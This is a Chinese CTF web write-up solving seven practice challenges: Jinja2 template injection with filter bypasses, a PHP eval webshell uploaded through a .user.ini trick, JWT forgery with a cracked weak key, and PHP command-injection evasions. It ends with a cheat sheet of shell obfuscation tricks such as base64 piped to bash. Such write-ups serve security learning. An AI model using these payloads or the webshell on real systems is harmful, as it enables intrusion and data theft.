---
title: "五象极限 Web方向 WP"
date: 2026-12-14 19:30:00
updated: 2026-12-14 19:30:00
categories: [安全]
tags: [SSTI, CTF, Web安全, 文件上传, JWT, RCE, Jinja2, PHP, 五象极限]
description: "五象极限 CTF Web 方向的 WriteUp：从 Jinja2 SSTI 的 WAF 双写绕过，到 nginx + .user.ini 文件上传、JWT 密钥爆破伪造管理员、以及 PHP 命令执行的各类绕过手法，附完整 payload 与原理分析。"
image: "/cover-wuxiang.jpg"
recommend: 1
---

![五象极限 Web方向 WriteUp 封面](/cover-wuxiang.jpg)

## 1. 小睦の名片生成器

首先 `{{7*7}}`，得到 49

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208190947591-393021194.png" alt="image-20261208190946693" style="zoom: 80%;" />

##### 存在 SSTI（服务端模板注入）

常见的 Web 模板引擎：

| 语言    | 引擎       | 表达式语法         |
| ------- | ---------- | ------------------ |
| Python  | **Jinja2** | `{{ }}`            |
| Python  | Tornado    | `{{ }}`            |
| PHP     | Twig       | `{{ }}`            |
| Node.js | Nunjucks   | `{{ }}`            |
| Java    | Freemarker | `${ }` 或 `<#...>` |

而 `{{7*7}}` 这种 `{{ }}` 语法，**高度指向 Python 系的 Jinja2 / Twig**。

```
{{config}}          # 拿到 Flask 配置对象，看有没有敏感信息
{{request}}         # 确认 request 对象可用
```

- `{{7*7}}` → 计算 `7*7`，输出 `49`
- `{{config}}` → 输出 `config` 这个对象
- `{{request}}` → 输出 `request` 这个对象

##### `config` 是什么

`config` 是 **Flask 全局配置对象**（就是 `app.config`）。Flask 启动时，会自动把一些全局对象注入到模板里，`config` 是其中之一。

它里面装的是应用的各种配置项，比如：

- 数据库连接串
- SECRET_KEY（密钥）
- 环境变量
- 各种自定义配置

##### `request` 是什么

`request` 是 **Flask 的请求对象**，代表当前这次 HTTP 请求。

它里面包含：

- 请求参数（`request.args`，即 URL 里的 `?a=xxx`）
- 表单数据（`request.form`）
- Cookie、headers

##### 依次输入 {{config}} {{request}}

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208201113276-368129529.png" alt="image-20261208201112501" style="zoom:67%;" /><img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208201201281-1271664489.png" alt="image-20261208201200500" style="zoom:67%;" />

确认是 Flask 然后

尝试该 payload `{{''.__class__.__mro__[1].__subclasses__()}}`

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208201749771-1769874734.png" alt="image-20261208201748916" style="zoom:67%;" />

发现存在 WAF。

都尝试一遍，定位黑名单。

```
{{'__class__'}}   {{'__mro__'}}   {{'__subclasses__'}}
{{'os'}}          {{'popen'}}     {{'read'}}
{{'__globals__'}} {{'__builtins__'}} {{'config'}}
```

发现存在 class、mro、subclasses、os、popen、globals、builtins 过滤。

尝试双写绕过

```
{{''.__classclass__.__mromro__[1].__subclassessubclasses__()[156].__ininitit__.__globaglobalsls__['popenpopen']('cat /flag').read()}}
```

解得 flag

```
flag{4260365f-9207-4746-baeb-824db1a8e330}
```

或者

```
{{''.__classclass__.__mromro__[1].__subclassessubclasses__()[156].__ininitit__.__globaglobalsls__['popenpopen']('cat /flag').read()}}
```

```
{{''.__classclass__.__mromro__[1].__subclassessubclasses__()[156].__ininitit__.__globaglobalsls__['__builtinsbuiltins__']['open']('/flag').read()}}
```

##### Q1: config 为什么会等同于 `''.__class__.__mro__[1].__subclasses__()`？

```
''                          随手可得的空字符串
.__class__                  → str 类
.__mro__                    → (str, object) —— 方法解析顺序，第 0 个是自己，第 1 个是基类
[1]                         → object（Python 里所有新式类的共同祖先）
.__subclasses__()           → 整个解释器当前加载的【所有类】的列表
[N]                         → 挑一个你想要的类（比如 os._wrap_close）
.__init__                   → 那个类的构造函数
.__globals__                → 那个构造函数所在模块的命名空间
```

它的逻辑是"**向上爬到根（object），再向下枚举所有后代**"

## 2. ez_upload

![image-20261208211932123](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208211932964-1753217922.png)

文件上传页面

先创建一个 shell.php 文件并且写入一句话木马 `<?php @eval($_POST['lingan']);?>`

![image-20261208212323354](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208212324423-1799775040.png)

shell.php.jpg、shell.php7 上传成功但是解析不了

shell.phtml、shell.php4 不允许

改变 MIME 类型

![image-20261208213424289](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208213425047-580280344.png)

![image-20261208213410626](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208213411976-1152137098.png)

还是解析不了

看看响应包，观察到：`Server: nginx`。

- `.htaccess`：主要用于 Apache 服务器配置。

  所以排除 .htaccess

尝试 .user.ini

`.user.ini` 是 PHP 的用户级配置文件，可以在特定目录及其子目录中修改部分 PHP 配置项。

它类似于 Apache 的 `.htaccess`，但作用对象不同：

- `.htaccess`：主要用于 Apache 服务器配置。
- `.user.ini`：用于 PHP 配置。

| 配置项              | 作用                                |
| ------------------- | ----------------------------------- |
| `auto_prepend_file` | 在 PHP 文件执行之前自动包含指定文件 |
| `auto_append_file`  | 在 PHP 文件执行之后自动包含指定文件 |

写入 .user.ini 文件 `auto_prepend_file=shell.php.jpg`

然后再上传 shell.php 并用 Burp Suite 进行改包，修改文件后缀 shell.php.jpg

![image-20261208231648614](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261208231649843-2017083892.png)

![image-20261209001912343](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209001913373-884641072.png)

使用蚁剑连接，执行 `cat /flag` 命令。注：https 改为 http，不然蚁剑会报错

![image-20261209001456007](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209001457198-1679559593.png)

**Q1: hint.php 为什么连接的是这个而不是我上传的文件？**

因为 **nginx 只把 `.php` 结尾的文件交给 PHP 执行**，你的 `shell.php.jpg` 永远轮不到执行；`.user.ini` 的作用是让 PHP 在执行**别的 PHP 文件**时，顺手把你的 jpg 内容"塞进去"执行。所以必须有一个真正的 `.php` 文件当**宿主**，而题目恰好在 uploads 目录里放了一个 —— `hint.php`。

## 3. 别样的游戏交流论坛 2

注册登录页面

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209191825050-1055303430.png" alt="image-20261209191823323" style="zoom:67%;" />

先注册一个账号，再登录使用 bp 抓包

![image-20261209192108036](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209192109722-759048344.png)

发现 token 格式，或许是考察 JWT 令牌伪造

使用在线网站进行解密：

![image-20261209192315124](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209192316820-177559487.png)

一个 JWT 长这样，**三个点分隔三段**：

```
eyJhbGci...  .  eyJpZCI6...  .  h8FPWSHnYPJjwaA...
   header        payload        signature
   (头)          (载荷)          (签名)
```

- **header**：`{"alg":"HS256","typ":"JWT"}` —— 说明用哪个算法签名

- **payload**：`{"id":6,"username":"t40372","role":"player",...}` —— 你的身份信息，**只是 Base64 编码，不是加密**，任何人拿工具就能解开（这也是为什么你在响应包/浏览器里能直接看到它）

- **signature**：服务端用**密钥**对 `header.payload` 算出来的 HMAC-SHA256 值

  爆破出密钥为 123456，然后将 player 改为 admin

  ![image-20261209233845964](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209233834735-1951168006.png)

  将 token 值进行修改，然后得到管理员身份进入后台。

![image-20261209233733345](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261209233735686-115676075.png)

## 4. 小左的老式电脑

![image-20261212144854308](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212144901642-1878152315.png)

打开是一个电脑桌面界面。F12 查看源码。

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212145000952-1992489438.png" alt="image-20261212144959995" style="zoom:67%;" />

```javascript
<script>
function openWin(id) { document.getElementById(id).classList.add('open'); }
function closeWin(id) { document.getElementById(id).classList.remove('open'); }
function toggleStart() { document.getElementById('startmenu').classList.toggle('open'); }
function tick() {
  var d = new Date();
  document.getElementById('clock').textContent = d.getHours() + ':' + ('0' + d.getMinutes()).slice(-2);
}
setInterval(tick, 1000); tick();

function loadSys() {
  fetch('/api/sysinfo').then(function (r) { return r.json(); }).then(function (d) {
    document.getElementById('regName').textContent = d.registered_to;
    document.getElementById('clue2').textContent = d.clue;
  });
}
loadSys();

function loadLocale() {
  fetch('/api/locale').then(function (r) { return r.json(); }).then(function (d) {
    document.getElementById('locName').textContent = d.locale;
    document.getElementById('clue4').textContent = d.clue;
  });
}
loadLocale();

function ieGo() {
  var v = document.getElementById('ieUrl').value.trim();
  fetch('/page?' + v).then(function (r) { return r.text(); }).then(function (t) {
    document.getElementById('iePage').innerHTML = t;
  });
}
ieGo();

function emptyBin() {
  fetch('/api/recycle', { method: 'POST' })
    .then(function (r) { return r.json(); })
    .then(function (d) { document.getElementById('binMsg').textContent = d.msg; });
}

function openSafe() {
  var code = document.getElementById('safeCode').value;
  fetch('/api/safe', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ code: code })
  }).then(function (r) { return r.json(); }).then(function (d) {
    if (d.flag) {
      document.getElementById('safeMsg').textContent = '保险箱打开了！' + d.flag;
    } else {
      document.getElementById('safeMsg').textContent = d.msg;
    }
  });
}

function renderDuel(d) {
  document.getElementById('duelImg').src = d.img;
  document.getElementById('duelMsg').textContent = d.msg;
  var box = document.getElementById('duelBtns');
  box.innerHTML = '';
  d.btns.forEach(function (b) {
    var btn = document.createElement('button');
    btn.className = 'btn98';
    btn.textContent = b.label;
    btn.onclick = (b.action === 'fight') ? fight : function () { closeWin('winDuel'); };
    box.appendChild(btn);
    box.appendChild(document.createTextNode(' '));
  });
  openWin('winDuel');
}
function oneClick() {
  fetch('/api/duel?stage=1').then(function (r) { return r.json(); }).then(renderDuel);
}
function fight() {
  fetch('/api/duel?stage=2').then(function (r) { return r.json(); }).then(renderDuel);
}
</script>
</body>
</html>
<!-- 保险箱线索 #1: wxjx -->
```

源码里的 `<script>` 部分把整个网站的 API 暴露了：

- `/api/sysinfo` — 系统属性
- `/page?...` — IE 浏览器
- `/api/locale` — 区域设置
- `POST /api/recycle` — 回收站
- `POST /api/safe {code}`
- `/api/duel` — 一键开箱

线索一：藏在源代码里面 `<!-- 保险箱线索 #1: wxjx -->`

线索二：修改 cookie 值，使得 user 以管理员身份登录

```html
<div class="hintline">据说user以「管理员」身份登录，才能看到完整注册信息。</div>
<div style="margin-top:10px;"><button class="btn98" onclick="loadSys()">刷新</button></div>
```

```javascript
function loadSys() {
  fetch('/api/sysinfo').then(function (r) { return r.json(); }).then(function (d) {
    document.getElementById('regName').textContent = d.registered_to;
    document.getElementById('clue2').textContent = d.clue;
  });
}
loadSys();
```

点击刷新触发 onclick=loadSys()

![image-20261212155408296](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212155412118-355110041.png)

线索三：

```html
<span>地址</span>
<input class="i98" id="ieUrl" value="page=about">
<button class="btn98" onclick="ieGo()">转到</button>
```

```javascript
function ieGo() {
  var v = document.getElementById('ieUrl').value.trim();
  fetch('/page?' + v).then(function (r) { return r.text(); }).then(function (t) {
    document.getElementById('iePage').innerHTML = t;
  });
}
ieGo();
```

点击地址触发 onclick=ieGo 函数

![image-20261212160818776](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212160819819-1763705718.png)

线索四：

```html
<div class="titlebar"><span class="t">区域设置</span><button onclick="closeWin('winLocale')">✕</button></div>
<div class="content gray">
  <table class="prop-table">
    <tr><td class="k">当前区域：</td><td id="locName">…</td></tr>
    <tr><td class="k">保险箱线索 #4：</td><td id="clue4">…</td></tr>
  </table>
  <div class="hintline">这台电脑的系统语言被改过，只认 z2Z 这种语言。</div>
  <div style="margin-top:10px;"><button class="btn98" onclick="loadLocale()">刷新</button></div>
</div>
</div>
```

```javascript
function loadLocale() {
  fetch('/api/locale').then(function (r) { return r.json(); }).then(function (d) {
    document.getElementById('locName').textContent = d.locale;
    document.getElementById('clue4').textContent = d.clue;
  });
}
loadLocale();
```

点击触发 onclick=loadLocale() 函数

![image-20261212162810043](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212162810979-1762965981.png)

则进行请求头修改 Accept-Language 改为 z2Z

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212162718106-383619984.png" alt="image-20261212162716808" style="zoom:67%;" />

得到 key

线索五：

![image-20261212162744253](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212162745148-828009807.png)

```javascript
function emptyBin() {
  fetch('/api/recycle', { method: 'POST' })
    .then(function (r) { return r.json(); })
    .then(function (d) { document.getElementById('binMsg').textContent = d.msg; });
}
```

```html
<div class="win" id="winBin" style="left:360px; top:250px; width:340px;">
  <div class="titlebar"><span class="t">回收站</span><button onclick="closeWin('winBin')">✕</button></div>
  <div class="content gray">
    <div style="margin-bottom:10px;">回收站里堆满了旧文件……</div>
    <button class="btn98" onclick="emptyBin()">清空回收站</button>
    <div id="binMsg" class="hintline"></div>
  </div>
</div>
```

点击 onclick 触发 emptyBin() 函数

修改请求地址 X-Forward-For 127.0.0.1

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212163152055-1070167153.png" alt="image-20261212163150851" style="zoom:67%;" />

将五个线索拼接起来

```
wxjx98doskeyzz
```

```html
<div>输入 5 段线索拼接的密码</div>
<div style="margin-top:10px;">
  <input class="i98" id="safeCode" placeholder="password">
  <button class="btn98" onclick="openSafe()">打开</button>
</div>
<div style="margin-top:12px;">
  <button class="btn98" onclick="oneClick()" style="background:#ffffcc;">⚡ 一键开箱</button>
</div>
<div id="safeMsg" class="hintline"></div>
```

```javascript
function openSafe() {
  var code = document.getElementById('safeCode').value;
  fetch('/api/safe', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ code: code })
  }).then(function (r) { return r.json(); }).then(function (d) {
    if (d.flag) {
      document.getElementById('safeMsg').textContent = '保险箱打开了！' + d.flag;
    } else {
      document.getElementById('safeMsg').textContent = d.msg;
    }
  });
```

路径：api/safe，POST 请求方式，json 格式

![image-20261212163755089](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212163756236-297665564.png)

解得 flag

## 5. 摇一摇

![image-20261212164134485](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212164135445-2046319357.png)

访问 /fl4gggg.php

```php
<?php
//flag in /flag

highlight_file(__FILE__);
error_reporting(0);
$a = $_GET['boy']?$_GET['boy']:'';
$b = $_GET['girl']?$_GET['girl']:'';
if($a!==$b&&md5($a)===md5($b)){
    if(isset($_GET['cmd'])){
        $cmd = $_GET['cmd'];
        if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|system|exec|shell_exec|tac|od|vi|vim/i", $cmd)){
            system($cmd);
        }
        else{
            die("小朋友再来一次吧~");
        }
    }
}
else{
    echo "小朋友快来玩呀~";
}
?>
```

md5 绕过：

```
?boy=QNKCDZO&girl=240610708
```

这个不行因为是强等于

用数组绕过

```
?boy[]=1&girl[]=2
```

禁用：`;` `cat` `flag` `空格` `数字` `$` `*` `more` `less` `head` `sort` `tail` `system` `exec` `tac` `od` `vi` `vim`

| 限制        | 绕过                                                         |
| ----------- | ------------------------------------------------------------ |
| 无分号      | 只传一条命令即可                                             |
| 空格        | 用 `%09`（Tab）或 `<`、`{IFS}` 不行（`$`被禁，`${IFS}`不行），可用 `%09` |
| `cat`       | `nl`、`grep`、`strings`、`rev`、`paste`、`uniq`、`base64` 等 |
| `flag` 字样 | 用 `/f???` 或 `/?lag` 通配                                   |
| 数字 0-9    | 参数如 `%09` 是编码后的，传输时不算字面数字，服务器解码后是 Tab |

```
?boy[]=1&girl[]=2&cmd=nl%09/f?ag
```

```
?boy[]=1&girl[]=2&cmd=rev%09/fl?g
?boy[]=1&girl[]=2&cmd=grep%09.%09/fl?g
?boy[]=1&girl[]=2&cmd=base64%09/f?ag
```

![image-20261212165353033](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212165354252-1496401068.png)

解得 flag

## 常见命令执行绕过手法总结

### 1. 读取文件命令的替代（禁 `cat` 时）

```
cat → tac、more、less、head、tail、nl、od、vi、vim
       被全禁时可用的替代：
       grep  .  /flag     # grep 匹配任意行
       awk   '{print}'    /flag
       sed   p            /flag
       strings /flag      # 打印可打印字符
       rev   /flag        # 内容反转，再 rev 一次回来
       paste /flag
       uniq  /flag
       diff  /flag /dev/null
       base64 /flag       # 编码后本地解码
       xxd /flag  hexdump /flag
       file -f /flag
       sort /flag
       zip -... 等压缩解包
       find / -name xxx  # 目录枚举
```

### 2. 空格绕过（禁 `` 时）

```
cat${IFS}/flag           # $IFS 内部字段分隔符（需 $ 可用）
cat$IFS/flag
cat</flag                # 输入重定向代替空格
cat\t→%09                # URL 编码的 Tab
cat%0a→换行  %0d
{cat,/flag}              # 花括号展开（bash），逗号代替空格
cat${IFS}$9/flag         # $9 为空变量
IFS=,;`cat<<<$IFS\flag`  # <<< here string
```

### 3. 关键字本身绕过（如直接禁 `cat`、`flag`）

**拼接/变量拼接**（需 `$` 可用）：

```
a=c;b=at;$a$b /flag
ca''t /flag              # 引号拼接：cat 变 ca''t 一样执行
ca\t /flag               # 反斜杠转义
c'a't /flag
```

**通配符**（`?` 匹配单字符，`*` 匹配任意）：

```
/f?ag    → /flag
/fl*     → /flag
/???g    → /flag（若目录没歧义）
/bin/cat 可写 /???/c?t 等组合
```

**编码绕过**：

```
echo Y2F0IC9mbGFn | base64 -d | bash
echo 636174... | xxd -r -p      # 十六进制
$(printf "\x63\x61\x74")        # printf 拼字符
$(rev <<< 'galf tac')           # 反转
```

**利用已存在文件名**：`/???/?????[@-[]` 等技巧匹配 `/bin/mail` 之类自带执行位文件。

### 4. 命令分隔/连接（禁 `;` 时）

```
|    管道
||   前面失败才执行
```

## 6. ezzz_ssti

<img src="https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212170054654-1729350377.png" alt="image-20261212165955512" style="zoom:67%;" />

返回 49

`{{config}}` `{{request}}` 均被过滤

过滤 globals、lipsum、os、popen、cat、flag、read

Jinja2 里 `~` 是**字符串拼接符号**（相当于 Python 的 `+`）。Jinja2 里点号取属性，**点后面只能跟一个"名字"**（identifier），即一整个连续的合法标识符

**`|attr(...)` 过滤器 = 点号取属性**

- `|`：Jinja2 的管道符，表示"把左边的值送进右边的过滤器处理"
- `attr('xxx')`：拿到左边这个对象，取出它名叫 `xxx` 的属性并返回

连起来读就是："把 `lipsum` 送进 attr 函数，取出它的 `__globals__` 属性"。

```
lipsum.__globals__   等价于   lipsum|attr('__globals__')
```

payload:

```
{{ (lipsum|attr('__gl'~'obals__'))['o'~'s']|attr('pop'~'en')(('ca'~'t /fla'~'g'))|attr('rea'~'d')() }}
```

## 7. ezzz_rce

```php
<?php

header('Content-Type: text/html; charset=utf-8');
highlight_file(__FILE__);
error_reporting(0);

$func = $_GET['func'];
$code = $_POST['wuxiang__jixian.ctf'];

$blacklist_functions = '/\b(system|passthru|shell_exec|popen|proc_open|pcntl_exec|call_user_func|call_user_func_array|assert|eval|create_function|array_map|uasort|array_filter|readfile|readgzfile|highlight_file|show_source|var_dump|var_export|print_r|printf|vprintf|debug_zval_dump|error_log|ini_get|ini_set|ini_alter|scandir|glob|opendir|include|include_once|require|require_once|file_get_contents|file_put_contents|fopen|fwrite|putenv|mb_send_mail|mail|phpinfo)\b/i';
$blacklist_code = '/\b(cat|tac|more|less|head|tail|php|awk|sed|flag|ls|sort|env|cp)\b/i';

if (preg_match($blacklist_functions, $func)) {
    die('Really? You think you can call that function?');
}

if (preg_match($blacklist_code, $code)) {
    die('NoNo! You can\'t use that command either.');
}

if (preg_match('/\s/',$code)) {
    die('Space is not allowed(｀ﾍ´)=3');
}

call_user_func($func, $code);
echo 'Done. But you see nothing :)';
?>
```

先对源代码进行审计

使用 GET 请求传入 func，POST 请求传入 wuxiang__jixian.ctf

观察到对传入的参数都有过滤

而 exec 没有被过滤，`/?func=exec`

而 wuxiang__jixian.ctf

```
tac flag.php > 8.txt
```

但是由于过滤，先进行绕过 `t""ac` → `tac`，`${IFS}` → 空格（${IFS} 代换空格），`fl*` → `flag.php`（*通配符绕过），`>8.txt`（重定向使得无回显有结果）

```
wuxiang_  [  jixian.ctf
   │      │      │
   │      │      └─ "[" 之后的字符原样保留（点保住了！）
   │      └─ "[" 被替换成 "_"
   └─ 这一段没有非法字符，原样保留

最终键名:  wuxiang_ + _ + jixian.ctf
        = wuxiang__jixian.ctf
```

最终 payload

```
GET:  http://target/?func=exec
POST: wuxiang_[jixian.ctf=t""ac${IFS}fl*>8.txt
```

![image-20261212190129360](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212190132535-2107982319.png)

![image-20261212190149604](https://img2024.cnblogs.com/blog/3823631/202612/3823631-20261212190150839-317895228.png)

得到 flag
